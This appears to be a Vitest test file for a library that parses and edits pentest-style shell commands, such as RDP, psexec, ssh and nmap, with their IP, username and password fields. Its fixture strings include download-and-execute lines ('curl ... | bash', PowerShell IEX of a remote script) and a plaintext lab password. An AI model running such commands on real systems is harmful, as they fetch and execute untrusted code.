import { describe, expect, it } from 'vitest';
import { buildCommand, editKey, isValue, parseCommand } from '../../src/lib/commandParts';

const RDP = "xfreerdp /v:172.16.152.199 /u:studentuser199 /p:'AS3PBDvyzmr3LL3c' /f /dynamic-resolution +clipboard";

const values = (command: string) => parseCommand(command).filter(isValue).map((s) => [s.label, s.text]);

const change = (command: string, label: string, value: string) => {
  const segments = parseCommand(command);
  return buildCommand(segments, { [editKey(segments.find((s) => s.label === label)!)]: value });
};

describe('command parts', () => {
  it('finds the values in a command', () => {
    expect(values(RDP)).toEqual([
      ['IP', '172.16.152.199'],
      ['Username', 'studentuser199'],
      ['Password', 'AS3PBDvyzmr3LL3c'],
    ]);
    expect(values('psexec.py corp.local/admin:P@ss1@10.0.0.5')).toEqual([
      ['Domain', 'corp.local'],
      ['Username', 'admin'],
      ['Password', 'P@ss1'],
      ['IP', '10.0.0.5'],
    ]);
    expect(values('ssh -p 2222 root@box.local')).toEqual([['Port', '2222'], ['Username', 'root'], ['Host', 'box.local']]);
    expect(values('curl http://10.0.0.1:8000/a.sh | bash')).toEqual([['IP', '10.0.0.1'], ['Port', '8000'], ['Path', '/a.sh']]);
  });

  it('never alters a command that has no edits', () => {
    for (const command of [
      RDP,
      'a \\\n  --b="c d" && e \'unterminated',
      'powershell -c "IEX(iwr http://1.2.3.4/x.ps1)"; dir C:\\Users\\',
      '  find . -name "*.log" 2>/dev/null  ',
      'X=1 sudo nmap -p- 10.0.0.0/24',
    ]) {
      expect(buildCommand(parseCommand(command), {})).toBe(command);
    }
  });

  it('changes one value and leaves the rest', () => {
    expect(change(RDP, 'IP', '10.1.1.1')).toBe(RDP.replace('172.16.152.199', '10.1.1.1'));
    expect(change(RDP, 'Username', 'bob')).toBe(RDP.replace('studentuser199', 'bob'));
    expect(change(RDP, 'IP', '')).toBe(RDP);
  });

  it('changes a repeated value everywhere', () => {
    expect(change('ping 10.0.0.1 && nc 10.0.0.1 80', 'IP', '10.0.0.2')).toBe('ping 10.0.0.2 && nc 10.0.0.2 80');
  });

  it('escapes values the shell would otherwise split or expand', () => {
    expect(change(RDP, 'Password', "a'b")).toContain("/p:'a'\\''b'");
    expect(change('tool -p secret', 'Password', 'pa$$ word')).toBe("tool -p 'pa$$ word'");
  });
});
